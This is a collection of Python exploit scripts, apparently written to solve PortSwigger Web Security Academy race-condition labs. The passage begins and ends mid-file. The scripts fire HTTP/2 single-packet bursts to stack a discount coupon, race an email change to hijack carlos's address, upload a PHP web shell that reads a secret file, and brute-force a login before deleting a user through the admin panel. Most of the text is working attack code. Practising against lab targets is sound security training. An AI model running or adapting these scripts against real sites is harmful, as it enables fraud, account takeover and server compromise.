            remove_coupon(session)
            _, total = get_cart_total(session)
            print(f"[*] Total after coupon removal: ${total:.2f}")

    print(f"[!] Gave up after {MAX_COMPOUND_ROUNDS} compound rounds. Final total: ${total:.2f} (need <= ${CREDIT:.2f}).")


if __name__ == "__main__":
    main()
```

===== race_email.py =====
```
import requests, re, socket, ssl, time, sys
from h2.connection import H2Connection
from h2.config import H2Configuration

HOST = "0a2d006003f0953781bf2f99007100ed.web-security-academy.net"
BASE = f"https://{HOST}"
EXPLOIT_ID = "0a3a006f034f95df815d2e75016f0071"
THROWAWAY = f"wiener@exploit-{EXPLOIT_ID}.exploit-server.net"
TARGET = "carlos@ginandjuice.shop"
EMAIL_API = f"https://exploit-{EXPLOIT_ID}.exploit-server.net"

s = requests.Session()

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

r = s.get(f"{BASE}/login", timeout=15)
csrf = get_csrf(r.text)
r = s.post(f"{BASE}/login", data={"csrf": csrf, "username": "wiener", "password": "peter"}, timeout=15)
print("login status:", r.status_code, r.url)

r = s.get(f"{BASE}/my-account", timeout=15)
csrf = get_csrf(r.text)
print("change-email csrf:", csrf)
if not csrf:
    print("NO CSRF FOUND - dumping page")
    print(r.text[:2000])
    sys.exit(1)

cookies = s.cookies.get_dict()
cookie_header = "; ".join(f"{k}={v}" for k, v in cookies.items())

def build_body(email):
    from urllib.parse import urlencode
    return urlencode({"csrf": csrf, "email": email}).encode()

body1 = build_body(THROWAWAY)
body2 = build_body(TARGET)

def send_race():
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    sock = socket.create_connection((HOST, 443), timeout=15)
    tls = ctx.wrap_socket(sock, server_hostname=HOST)
    assert tls.selected_alpn_protocol() == "h2"

    conn = H2Connection(config=H2Configuration(client_side=True))
    conn.initiate_connection()
    tls.sendall(conn.data_to_send())

    streams = []
    for body in (body1, body2):
        sid = conn.get_next_available_stream_id()
        headers = [
            (":method", "POST"),
            (":authority", HOST),
            (":scheme", "https"),
            (":path", "/my-account/change-email"),
            ("cookie", cookie_header),
            ("content-type", "application/x-www-form-urlencoded"),
            ("content-length", str(len(body))),
        ]
        conn.send_headers(sid, headers, end_stream=False)
        conn.send_data(sid, body[:-1], end_stream=False)
        streams.append((sid, body[-1:]))

    tls.sendall(conn.data_to_send())

    for sid, last_byte in streams:
        conn.send_data(sid, last_byte, end_stream=True)
    tls.sendall(conn.data_to_send())

    responses = {}
    end_time = time.time() + 5
    while time.time() < end_time:
        tls.settimeout(1)
        try:
            data = tls.recv(65535)
        except socket.timeout:
            continue
        if not data:
            break
        events = conn.receive_data(data)
        for event in events:
            cls = type(event).__name__
            if cls == "ResponseReceived":
                sid = event.stream_id
                status = None
                for k, v in event.headers:
                    if k == b":status" or k == ":status":
                        status = v
                responses[sid] = status
        out = conn.data_to_send()
        if out:
            tls.sendall(out)
    tls.close()
    return responses

resp = send_race()
print("race responses:", resp)

time.sleep(2)

r = s.get(f"{EMAIL_API}/email", timeout=15)
print("email list status:", r.status_code)
print(r.text[:3000])
```

===== race_final.py =====
```
import socket
import ssl
import re
import math
import time
import requests
from urllib.parse import urlparse

LAB = "https://0a260074045b554d80b1e9d800d700d0.web-security-academy.net"
CREDS = {"username": "wiener", "password": "peter"}
JACKET_PRODUCT_ID = "1"
CREDIT = 50.00
JACKET_PRICE = 1337.00
BURST_SIZE = 60
MAX_ATTEMPTS = 6
HTTP_TIMEOUT = 15
COOLDOWN_SECONDS = 8

parsed = urlparse(LAB)
HOST = parsed.hostname
PORT = 443

CSRF_RE = re.compile(r'name="csrf" value="([^"]+)"')
PRICE_RE = re.compile(r'\$([0-9]+\.[0-9]{2})')


def with_retry(fn, *args, retries=4, label="request", **kwargs):
    last_exc = None
    for attempt in range(1, retries + 1):
        try:
            return fn(*args, **kwargs)
        except Exception as e:
            last_exc = e
            wait = 2 * attempt
            print(f"[!] {label} failed ({e}), retrying in {wait}s... ({attempt}/{retries})")
            time.sleep(wait)
    raise last_exc


def get_csrf(session, path):
    r = with_retry(session.get, f"{LAB}{path}", timeout=HTTP_TIMEOUT, label=f"GET {path}")
    m = CSRF_RE.search(r.text)
    return (m.group(1) if m else None), r.text


def login(session):
    csrf, _ = get_csrf(session, "/login")
    with_retry(session.post, f"{LAB}/login", data={
        "csrf": csrf, "username": CREDS["username"], "password": CREDS["password"]
    }, timeout=HTTP_TIMEOUT, label="login POST")


def add_to_cart(session):
    csrf, _ = get_csrf(session, f"/product?productId={JACKET_PRODUCT_ID}")
    with_retry(session.post, f"{LAB}/cart", data={
        "csrf": csrf, "productId": JACKET_PRODUCT_ID, "redir": "PRODUCT", "quantity": "1"
    }, timeout=HTTP_TIMEOUT, label="add-to-cart POST")


def get_cart_total(session):
    r = with_retry(session.get, f"{LAB}/cart", timeout=HTTP_TIMEOUT, label="GET /cart")
    prices = PRICE_RE.findall(r.text)
    return r.text, (float(prices[-1]) if prices else None)


def remove_coupon(session):
    csrf, _ = get_csrf(session, "/cart")
    with_retry(session.post, f"{LAB}/cart/coupon/remove", data={
        "csrf": csrf, "coupon": "PROMO20"
    }, timeout=HTTP_TIMEOUT, label="remove-coupon POST")


def checkout(session):
    csrf, _ = get_csrf(session, "/cart")
    r = with_retry(session.post, f"{LAB}/cart/checkout", data={"csrf": csrf}, timeout=HTTP_TIMEOUT, label="checkout POST")
    return r.status_code, r.text


def cookie_header(session):
    jar = session.cookies.get_dict()
    return "; ".join(f"{k}={v}" for k, v in jar.items())


def build_request_bytes(csrf, cookies):
    body = f"csrf={csrf}&coupon=PROMO20"
    req = (
        f"POST /cart/coupon HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Cookie: {cookies}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
        f"{body}"
    ).encode()
    return req[:-1], req[-1:]


def open_connection():
    ctx = ssl.create_default_context()
    raw = socket.create_connection((HOST, PORT), timeout=8)
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    sock = ctx.wrap_socket(raw, server_hostname=HOST)
    return sock


def tight_loop_burst(csrf, cookies, n):
    head, tail = build_request_bytes(csrf, cookies)

    socks = []
    for i in range(n):
        try:
            s = open_connection()
            s.sendall(head)
            socks.append(s)
        except Exception:
            pass
    print(f"[*]     {len(socks)}/{n} connections ready. Firing tight-loop burst now...")

    t0 = time.perf_counter()
    for s in socks:
        try:
            s.sendall(tail)
        except Exception:
            pass
    t1 = time.perf_counter()
    print(f"[*]     burst fired in {(t1 - t0) * 1000:.2f}ms across {len(socks)} connections")

    for s in socks:
        try:
            s.close()
        except Exception:
            pass


def main():
    session = requests.Session()
    print("[*] Logging in and adding jacket to cart...")
    login(session)
    add_to_cart(session)

    for attempt in range(1, MAX_ATTEMPTS + 1):
        _, total = get_cart_total(session)
        print(f"[*] Attempt {attempt}: cart total before burst: ${total:.2f}")

        if total <= CREDIT:
            print(f"[+] Total ${total:.2f} already within credit! Checking out...")
            status, body = checkout(session)
            print(f"[*] Checkout status: {status}")
            if "congratulations" in body.lower() or "solved" in body.lower():
                print("[+] LAB SOLVED")
            return

        csrf, _ = get_csrf(session, "/cart")
        cookies = cookie_header(session)
        tight_loop_burst(csrf, cookies, BURST_SIZE)

        print(f"[*]     cooling down {COOLDOWN_SECONDS}s before checking result...")
        time.sleep(COOLDOWN_SECONDS)

        _, new_total = get_cart_total(session)
        if new_total is None:
            print("[!] Could not read cart total after burst, skipping")
            continue

        ratio = new_total / total if new_total < total else 1
        stacks = round(math.log(ratio, 0.8)) if ratio < 1 else 0
        print(f"[*] Attempt {attempt}: ${total:.2f} -> ${new_total:.2f}  (~{stacks} stack(s))")

        if new_total <= CREDIT:
            print(f"[+] Total ${new_total:.2f} within credit ${CREDIT:.2f}! Checking out...")
            status, body = checkout(session)
            print(f"[*] Checkout status: {status}")
            if "congratulations" in body.lower() or "solved" in body.lower():
                print("[+] LAB SOLVED")
            else:
                print("[*] Checkout response snippet:", body[:400])
            return

        print(f"[*] Not enough yet. Removing coupon...")
        remove_coupon(session)
        print(f"[*]     cooling down {COOLDOWN_SECONDS}s before next burst...")
        time.sleep(COOLDOWN_SECONDS)

    print(f"[!] Gave up after {MAX_ATTEMPTS} attempts.")


if __name__ == "__main__":
    main()
```

===== race_h2_final.py =====
```
#!/usr/bin/env python3
import socket, ssl, time, re, sys
import requests
from urllib.parse import urlparse
import h2.connection

LAB = "https://0a72000803b605ef80aba3ee002b0069.web-security-academy.net"
HOST = urlparse(LAB).netloc
USER = "wiener"
PASS = "peter"
JACKET_ID = 1
N = 25
TIMEOUT = 10

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

def get_total(html):
    m = re.search(r'Total:</th>\s*<th>\$?([\d.,]+)</th>', html)
    return m.group(1) if m else None

def log(msg):
    print(f"[+] {msg}", flush=True)

def main():
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0"})

    r = s.get(f"{LAB}/login", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    r = s.post(f"{LAB}/login", data={"csrf": csrf, "username": USER, "password": PASS}, timeout=TIMEOUT)
    if "/my-account" not in r.url:
        print("FATAL: login failed"); sys.exit(1)
    log("Logged in.")

    # make sure cart has exactly the jacket, clean (no coupon)
    r = s.get(f"{LAB}/cart", timeout=TIMEOUT)
    total = get_total(r.text)
    log(f"Current cart total: ${total}")
    if total != "1337.00":
        r = s.get(f"{LAB}/product?productId={JACKET_ID}", timeout=TIMEOUT)
        csrf = get_csrf(r.text)
        s.post(f"{LAB}/cart", data={"csrf": csrf, "productId": str(JACKET_ID), "redir": "PRODUCT", "quantity": "1"}, timeout=TIMEOUT)
        log("Jacket (re)added.")

    r = s.get(f"{LAB}/cart", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    cookie = "; ".join(f"{k}={v}" for k, v in s.cookies.get_dict().items())
    log(f"Cart csrf={csrf}, total now ${get_total(r.text)}")

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.set_alpn_protocols(["h2"])
    raw = socket.create_connection((HOST, 443), timeout=10)
    sock = ctx.wrap_socket(raw, server_hostname=HOST)
    if sock.selected_alpn_protocol() != "h2":
        print("FATAL: server did not negotiate HTTP/2."); sys.exit(1)
    log("HTTP/2 negotiated.")

    conn = h2.connection.H2Connection()
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())
    sock.settimeout(2)
    try:
        data = sock.recv(65535)
        conn.receive_data(data)
        sock.sendall(conn.data_to_send())
    except socket.timeout:
        pass

    body = f"csrf={csrf}&coupon=PROMO20".encode()
    headers = [
        (":method", "POST"), (":path", "/cart/coupon"), (":scheme", "https"), (":authority", HOST),
        ("cookie", cookie), ("content-type", "application/x-www-form-urlencoded"),
        ("content-length", str(len(body))),
    ]

    log(f"Building {N} multiplexed requests...")
    for _ in range(N):
        sid = conn.get_next_available_stream_id()
        conn.send_headers(sid, headers, end_stream=False)
        conn.send_data(sid, body, end_stream=True)

    payload = conn.data_to_send()
    log(f"Firing {N} requests in one write ({len(payload)} bytes)...")
    t0 = time.perf_counter()
    sock.sendall(payload)
    t1 = time.perf_counter()
    log(f"Write completed in {(t1 - t0) * 1000:.2f}ms")

    # read responses this time, briefly, to count real successes
    sock.settimeout(3)
    applied_count = 0
    try:
        while True:
            data = sock.recv(65535)
            if not data:
                break
            events = conn.receive_data(data)
            for ev in events:
                if hasattr(ev, "headers"):
                    pass
            sock.sendall(conn.data_to_send())
    except (socket.timeout, OSError):
        pass
    sock.close()

    time.sleep(1.5)
    total = None
    for attempt in range(5):
        try:
            r = s.get(f"{LAB}/cart", timeout=TIMEOUT)
            total = get_total(r.text)
            if total:
                break
        except Exception as e:
            log(f"cart check attempt {attempt+1} failed ({e}), retrying...")
            time.sleep(2 * (attempt + 1))

    if total is None:
        print("[-] Could not read cart total. Check browser manually.")
    else:
        log(f"Cart total after burst: ${total}")
        try:
            val = float(total.replace(",", ""))
            if val <= 50.00:
                log("UNDER STORE CREDIT — go checkout now!")
            else:
                log(f"Still above $50 store credit (started at $1337.00).")
        except ValueError:
            pass

if __name__ == "__main__":
    main()
```

===== race_h2_singlepacket.py =====
```
#!/usr/bin/env python3
import socket, ssl, time, re, sys
import requests
from urllib.parse import urlparse
import h2.connection

LAB = "https://0a72000803b605ef80aba3ee002b0069.web-security-academy.net"
HOST = urlparse(LAB).netloc
USER = "wiener"
PASS = "peter"
JACKET_ID = 1
N = 25            # requests multiplexed on the single connection
TIMEOUT = 10

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

def log(msg):
    print(f"[+] {msg}", flush=True)

def main():
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0"})

    r = s.get(f"{LAB}/login", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    r = s.post(f"{LAB}/login", data={"csrf": csrf, "username": USER, "password": PASS},
               timeout=TIMEOUT)
    if "/my-account" not in r.url:
        print("FATAL: login failed"); sys.exit(1)
    log("Logged in.")

    r = s.get(f"{LAB}/product?productId={JACKET_ID}", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    s.post(f"{LAB}/cart", data={"csrf": csrf, "productId": str(JACKET_ID), "redir": "PRODUCT", "quantity": "1"},
           timeout=TIMEOUT)
    log("Jacket added to cart.")

    r = s.get(f"{LAB}/cart", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    if not csrf:
        print("FATAL: no csrf on cart page"); sys.exit(1)
    cookie = "; ".join(f"{k}={v}" for k, v in s.cookies.get_dict().items())
    log(f"Cart csrf={csrf}")

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.set_alpn_protocols(["h2"])
    raw = socket.create_connection((HOST, 443), timeout=10)
    sock = ctx.wrap_socket(raw, server_hostname=HOST)
    if sock.selected_alpn_protocol() != "h2":
        print("FATAL: server did not negotiate HTTP/2 — single-packet attack needs h2 support.")
        sys.exit(1)
    log("HTTP/2 negotiated on single connection.")

    conn = h2.connection.H2Connection()
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())

    sock.settimeout(2)
    try:
        data = sock.recv(65535)
        conn.receive_data(data)
        sock.sendall(conn.data_to_send())
    except socket.timeout:
        pass

    body = f"csrf={csrf}&coupon=PROMO20".encode()
    headers = [
        (":method", "POST"), (":path", "/cart/coupon"), (":scheme", "https"), (":authority", HOST),
        ("cookie", cookie), ("content-type", "application/x-www-form-urlencoded"),
        ("content-length", str(len(body))),
    ]

    log(f"Building {N} multiplexed requests on one connection...")
    for _ in range(N):
        sid = conn.get_next_available_stream_id()
        conn.send_headers(sid, headers, end_stream=False)
        conn.send_data(sid, body, end_stream=True)

    payload = conn.data_to_send()
    log(f"Firing all {N} requests in a single write ({len(payload)} bytes)...")
    t0 = time.perf_counter()
    sock.sendall(payload)
    t1 = time.perf_counter()
    log(f"Write completed in {(t1 - t0) * 1000:.2f}ms")
    sock.close()

    time.sleep(1.5)
    total = None
    for attempt in range(5):
        try:
            r = s.get(f"{LAB}/cart", timeout=TIMEOUT)
            m = re.search(r'Total:\s*\$?([\d.,]+)', r.text)
            if m:
                total = m.group(1)
                break
        except Exception as e:
            log(f"cart check attempt {attempt+1} failed ({e}), backing off...")
            time.sleep(2 * (attempt + 1))

    if total is None:
        print("[-] Could not read cart total. Check browser manually.")
    else:
        log(f"Cart total after burst: ${total}")
        try:
            val = float(total.replace(",", ""))
            if val <= 50.00:
                log("UNDER STORE CREDIT — go checkout now!")
            else:
                log("Still above $50 store credit.")
        except ValueError:
            pass

if __name__ == "__main__":
    main()
```

===== race_lab7.py =====
```
import asyncio
import aiohttp
import re
import sys

LAB = "https://0a57000c047f19278289107e00850098.web-security-academy.net"
CREDS = {"username": "wiener", "password": "peter"}

EXPLOIT_PHP = b"<?php echo file_get_contents('/home/carlos/secret'); ?>"

CSRF_RE = re.compile(r'name="csrf" value="([^"]+)"')

async def get_csrf(session, path):
    async with session.get(f"{LAB}{path}") as resp:
        text = await resp.text()
        m = CSRF_RE.search(text)
        return m.group(1) if m else None

async def login(session):
    csrf = await get_csrf(session, "/login")
    async with session.post(f"{LAB}/login", data={
        "csrf": csrf, "username": CREDS["username"], "password": CREDS["password"]
    }) as resp:
        await resp.read()

async def race_attempt(session, attempt_num):
    csrf = await get_csrf(session, "/my-account")
    if not csrf:
        return None

    form = aiohttp.FormData()
    form.add_field("csrf", csrf)
    form.add_field("user", CREDS["username"])
    form.add_field("avatar", EXPLOIT_PHP, filename="exploit.php", content_type="image/jpeg")

    post_task = asyncio.create_task(session.post(f"{LAB}/my-account/avatar", data=form))

    # fire a burst of GETs immediately, racing the upload->validate->delete window
    get_tasks = [
        asyncio.create_task(session.get(f"{LAB}/files/avatars/exploit.php"))
        for _ in range(30)
    ]

    post_resp = await post_task
    await post_resp.read()

    results = await asyncio.gather(*get_tasks, return_exceptions=True)
    for r in results:
        if isinstance(r, Exception):
            continue
        body = await r.text()
        if "carlos" in body.lower() or ("<?php" not in body and len(body) > 0 and r.status == 200 and "secret" not in body.lower() and body.strip()):
            if r.status == 200 and "<?php" not in body:
                # looks like real PHP execution output, not the raw source
                return body.strip()
    return None

async def main():
    async with aiohttp.ClientSession() as session:
        await login(session)
        print("[*] Logged in. Starting race attempts...")

        for attempt in range(1, 41):
            result = await race_attempt(session, attempt)
            if result:
                print(f"[+] SECRET FOUND on attempt {attempt}: {result}")
                sys.exit(0)
            else:
                print(f"[-] Attempt {attempt}: no hit, retrying...")

        print("[!] No secret found after 40 attempts. Consider raising burst size or attempt count.")

if __name__ == "__main__":
    asyncio.run(main())
```

===== race_limitoverrun.py =====
```
import asyncio
import aiohttp
import re
import math

LAB = "https://0a260074045b554d80b1e9d800d700d0.web-security-academy.net"
CREDS = {"username": "wiener", "password": "peter"}
BURST_SIZE = 50
MAX_ROUNDS = 25
CREDIT = 45.77
JACKET_PRODUCT_ID = "1"
JACKET_PRICE = 1337.00

CSRF_RE = re.compile(r'name="csrf" value="([^"]+)"')
PRICE_RE = re.compile(r'\$([0-9]+\.[0-9]{2})')

async def get_csrf(session, path):
    async with session.get(f"{LAB}{path}") as resp:
        text = await resp.text()
        m = CSRF_RE.search(text)
        return (m.group(1) if m else None), text

async def login(session):
    csrf, _ = await get_csrf(session, "/login")
    async with session.post(f"{LAB}/login", data={
        "csrf": csrf, "username": CREDS["username"], "password": CREDS["password"]
    }) as resp:
        await resp.read()

async def add_to_cart(session):
    csrf, _ = await get_csrf(session, f"/product?productId={JACKET_PRODUCT_ID}")
    async with session.post(f"{LAB}/cart", data={
        "csrf": csrf, "productId": JACKET_PRODUCT_ID, "redir": "PRODUCT", "quantity": "1"
    }) as resp:
        await resp.read()

async def get_cart_total(session):
    async with session.get(f"{LAB}/cart") as resp:
        text = await resp.text()
    prices = PRICE_RE.findall(text)
    return text, (float(prices[-1]) if prices else None)

async def coupon_burst(session, csrf):
    tasks = [
        session.post(f"{LAB}/cart/coupon", data={"csrf": csrf, "coupon": "PROMO20"})
        for _ in range(BURST_SIZE)
    ]
    responses = await asyncio.gather(*tasks, return_exceptions=True)
    for r in responses:
        if not isinstance(r, Exception):
            await r.read()

async def checkout(session):
    csrf, _ = await get_csrf(session, "/cart")
    async with session.post(f"{LAB}/cart/checkout", data={"csrf": csrf}) as resp:
        body = await resp.text()
        return resp.status, body

async def attempt_round(round_num):
    connector = aiohttp.TCPConnector(limit=0)
    async with aiohttp.ClientSession(connector=connector) as session:
        await login(session)
        await add_to_cart(session)

        _, before = await get_cart_total(session)
        csrf, _ = await get_csrf(session, "/cart")
        await coupon_burst(session, csrf)
        _, after = await get_cart_total(session)

        if before is None or after is None or after >= before:
            print(f"[*] Round {round_num}: no discount landed (total stayed ${after})")
            return None, None

        ratio = after / before
        # each successful stack multiplies by 0.8
        stacks = round(math.log(ratio, 0.8)) if ratio < 1 else 0
        print(f"[*] Round {round_num}: ${before:.2f} -> ${after:.2f}  (~{stacks} stack(s) landed)")

        if after <= CREDIT:
            print(f"[+] Total ${after:.2f} is within credit ${CREDIT}! Checking out...")
            status, body = await checkout(session)
            print(f"[*] Checkout status: {status}")
            if "congratulations" in body.lower() or "solved" in body.lower() or "lab is now solved" in body.lower():
                print("[+] LAB SOLVED")
            else:
                print("[*] Checkout response snippet:", body[:400])
            return after, True
        return after, False

async def main():
    best = JACKET_PRICE
    for round_num in range(1, MAX_ROUNDS + 1):
        after, solved = await attempt_round(round_num)
        if solved:
            return
        if after is not None and after < best:
            best = after
    print(f"[!] Gave up after {MAX_ROUNDS} rounds. Best total seen: ${best:.2f} (need <= ${CREDIT}). Consider raising BURST_SIZE.")

if __name__ == "__main__":
    asyncio.run(main())
```

===== race_login.py =====
```
import re, ssl, socket, sys, time
import requests
from h2.connection import H2Connection
from h2.config import H2Configuration
from h2.events import ResponseReceived, DataReceived, StreamEnded

LAB = "0ad0005903bcc02f80a280ed00df00df.web-security-academy.net"
BASE = f"https://{LAB}"
TARGET_USER = "carlos"

PASSWORDS = ["123123","abc123","football","monkey","letmein","shadow","master",
"666666","qwertyuiop","123321","mustang","123456","password","12345678","qwerty",
"123456789","12345","1234","111111","1234567","dragon","1234567890","michael",
"x654321","superman","1qaz2wsx","baseball","7777777","121212","000000"]

def get_csrf_and_cookie():
    s = requests.Session()
    r = s.get(f"{BASE}/login", timeout=10)
    m = re.search(r'name="csrf" value="([^"]+)"', r.text)
    if not m:
        print("[!] Could not find csrf token on /login page")
        sys.exit(1)
    csrf = m.group(1)
    cookie = s.cookies.get("session")
    print(f"[+] csrf={csrf} session={cookie}")
    return csrf, cookie

def build_body(csrf, username, password):
    return f"csrf={csrf}&username={username}&password={password}"

def fire_race(csrf, cookie, passwords):
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    raw = socket.create_connection((LAB, 443), timeout=10)
    sock = ctx.wrap_socket(raw, server_hostname=LAB)
    assert sock.selected_alpn_protocol() == "h2"

    config = H2Configuration(client_side=True)
    conn = H2Connection(config=config)
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())

    stream_pw = {}
    for pw in passwords:
        sid = conn.get_next_available_stream_id()
        body = build_body(csrf, TARGET_USER, pw)
        headers = [
            (":method", "POST"),
            (":authority", LAB),
            (":scheme", "https"),
            (":path", "/login"),
            ("cookie", f"session={cookie}"),
            ("content-type", "application/x-www-form-urlencoded"),
            ("content-length", str(len(body))),
        ]
        conn.send_headers(sid, headers, end_stream=False)
        conn.send_data(sid, body.encode(), end_stream=True)
        stream_pw[sid] = pw

    payload = conn.data_to_send()
    print(f"[+] Firing {len(passwords)} requests in one packet ({len(payload)} bytes)...")
    sock.sendall(payload)

    status_by_stream = {}
    body_by_stream = {}
    sock.settimeout(5)
    start = time.time()
    while time.time() - start < 6:
        try:
            data = sock.recv(65535)
            if not data:
                break
        except socket.timeout:
            break
        events = conn.receive_data(data)
        for event in events:
            if isinstance(event, ResponseReceived):
                headers = dict(event.headers)
                status = headers.get(b":status", b"?").decode()
                status_by_stream[event.stream_id] = status
            if isinstance(event, DataReceived):
                body_by_stream.setdefault(event.stream_id, b"")
                body_by_stream[event.stream_id] += event.data
                conn.acknowledge_received_data(len(event.data), event.stream_id)
        out = conn.data_to_send()
        if out:
            sock.sendall(out)

    try:
        sock.close()
    except Exception:
        pass

    results = {}
    for sid, pw in stream_pw.items():
        status = status_by_stream.get(sid, "NO_RESPONSE")
        body = body_by_stream.get(sid, b"").decode(errors="replace")
        results[pw] = (status, body)
    return results

def main():
    csrf, cookie = get_csrf_and_cookie()
    results = fire_race(csrf, cookie, PASSWORDS)

    hits = [pw for pw, (status, body) in results.items() if status == "302"]

    shown_bodies = 0
    for pw, (status, body) in results.items():
        marker = " <<<< HIT" if status == "302" else ""
        print(f"  {pw:15s} -> {status}{marker}")
        if status != "302" and shown_bodies < 3 and body.strip():
            snippet = re.sub(r'\s+', ' ', body)[:300]
            print(f"      body: {snippet}")
            shown_bodies += 1

    if not hits:
        print("\n[!] No 302 found. Check the body snippets above for the real error (CSRF reject vs invalid creds vs lockout).")
        sys.exit(1)

    password = hits[0]
    print(f"\n[+] FOUND PASSWORD: {password}")

    s = requests.Session()
    r = s.get(f"{BASE}/login", timeout=10)
    m = re.search(r'name="csrf" value="([^"]+)"', r.text)
    login_csrf = m.group(1)
    r = s.post(f"{BASE}/login", data={"csrf": login_csrf, "username": TARGET_USER, "password": password}, timeout=10, allow_redirects=True)
    if "carlos" not in r.text and "/my-account" not in r.url:
        print("[!] Login as carlos may have failed, check manually.")
        print(r.url)
    else:
        print(f"[+] Logged in as carlos. Current URL: {r.url}")

    r = s.get(f"{BASE}/admin", timeout=10)
    m2 = re.search(r'name="csrf" value="([^"]+)"', r.text)
    admin_csrf = m2.group(1) if m2 else None
    print(f"[+] Admin page fetched, csrf={admin_csrf}")

    if admin_csrf:
        r = s.post(f"{BASE}/admin/delete", data={"csrf": admin_csrf, "username": TARGET_USER}, timeout=10)
        print(f"[+] Delete carlos response status: {r.status_code}")
        print("[+] Check lab status now.")
    else:
        print("[!] Could not find admin delete csrf, check /admin page manually.")

if __name__ == "__main__":
    main()
```

===== race_loop.py =====
```
import requests, re, socket, ssl, time, sys
from h2.connection import H2Connection
from h2.config import H2Configuration
from urllib.parse import urlencode

HOST = "0a2d006003f0953781bf2f99007100ed.web-security-academy.net"
BASE = f"https://{HOST}"
EXPLOIT_ID = "0a3a006f034f95df815d2e75016f0071"
THROWAWAY = f"wiener@exploit-{EXPLOIT_ID}.exploit-server.net"
TARGET = "carlos@ginandjuice.shop"
EMAIL_API = f"https://exploit-{EXPLOIT_ID}.exploit-server.net"

s = requests.Session()

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

r = s.get(f"{BASE}/login", timeout=15)
csrf = get_csrf(r.text)
r = s.post(f"{BASE}/login", data={"csrf": csrf, "username": "wiener", "password": "peter"}, timeout=15)
print("login status:", r.status_code)

def build_body(email, csrf):
    return urlencode({"csrf": csrf, "email": email}).encode()

def send_race(csrf, cookie_header):
    body1 = build_body(THROWAWAY, csrf)
    body2 = build_body(TARGET, csrf)

    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    sock = socket.create_connection((HOST, 443), timeout=15)
    tls = ctx.wrap_socket(sock, server_hostname=HOST)
    assert tls.selected_alpn_protocol() == "h2"

    conn = H2Connection(config=H2Configuration(client_side=True))
    conn.initiate_connection()
    tls.sendall(conn.data_to_send())

    streams = []
    for body in (body1, body2):
        sid = conn.get_next_available_stream_id()
        headers = [
            (":method", "POST"),
            (":authority", HOST),
            (":scheme", "https"),
            (":path", "/my-account/change-email"),
            ("cookie", cookie_header),
            ("content-type", "application/x-www-form-urlencoded"),
            ("content-length", str(len(body))),
        ]
        conn.send_headers(sid, headers, end_stream=False)
        conn.send_data(sid, body[:-1], end_stream=False)
        streams.append((sid, body[-1:]))

    tls.sendall(conn.data_to_send())
    for sid, last_byte in streams:
        conn.send_data(sid, last_byte, end_stream=True)
    tls.sendall(conn.data_to_send())

    end_time = time.time() + 3
    while time.time() < end_time:
        tls.settimeout(1)
        try:
            data = tls.recv(65535)
        except socket.timeout:
            continue
        if not data:
            break
        conn.receive_data(data)
        out = conn.data_to_send()
        if out:
            tls.sendall(out)
    tls.close()

def get_latest_confirm_link_for_carlos():
    r = requests.get(f"{EMAIL_API}/email", timeout=15)
    html = r.text
    # split into row blocks, check each row's dirty-body for carlos mention + grab its link
    rows = re.findall(r'<tr>(.*?)</tr>', html, re.DOTALL)
    for row in reversed(rows):  # newest likely last, check all
        if "carlos@ginandjuice.shop" in row and "confirm your email change to carlos" in row:
            m = re.search(r'href="([^"]*confirm-email[^"]*)"', row)
            if m:
                return m.group(1).replace("&amp;", "&")
    return None

MAX_TRIES = 15
for attempt in range(1, MAX_TRIES + 1):
    r = s.get(f"{BASE}/my-account", timeout=15)
    csrf = get_csrf(r.text)
    cookies = s.cookies.get_dict()
    cookie_header = "; ".join(f"{k}={v}" for k, v in cookies.items())

    send_race(csrf, cookie_header)
    time.sleep(1.5)

    link = get_latest_confirm_link_for_carlos()
    if link:
        print(f"\n*** WIN on attempt {attempt} ***")
        print("Confirmation link:", link)
        break
    else:
        print(f"attempt {attempt}: no win yet")
else:
    print("No win after", MAX_TRIES, "attempts - rerun the loop again")
```

===== race_oneshot.py =====
```
#!/usr/bin/env python3
"""
race_oneshot.py — single maximal-burst race condition attack
Lab: Limit overrun race conditions (PortSwigger)
Strategy: raw-socket single-packet attack, ONE burst, NO retries, NO warm-up.
"""
import re
import socket
import ssl
import sys
import time
import requests
from urllib.parse import urlparse

LAB = "https://0a72000803b605ef80aba3ee002b0069.web-security-academy.net"
HOST = urlparse(LAB).netloc
USER = "wiener"
PASS = "peter"
JACKET_PRODUCT_ID = 1
BURST_SIZE = 90          # number of parallel coupon-apply connections
TIMEOUT = 10

def log(msg):
    print(f"[+] {msg}", flush=True)

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

def main():
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0"})

    # 1. Login
    log("Fetching login page...")
    r = s.get(f"{LAB}/login", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    if not csrf:
        print("FATAL: no csrf on login page"); sys.exit(1)
    r = s.post(f"{LAB}/login", data={"csrf": csrf, "username": USER, "password": PASS},
               timeout=TIMEOUT, allow_redirects=True)
    if "/my-account" not in r.url:
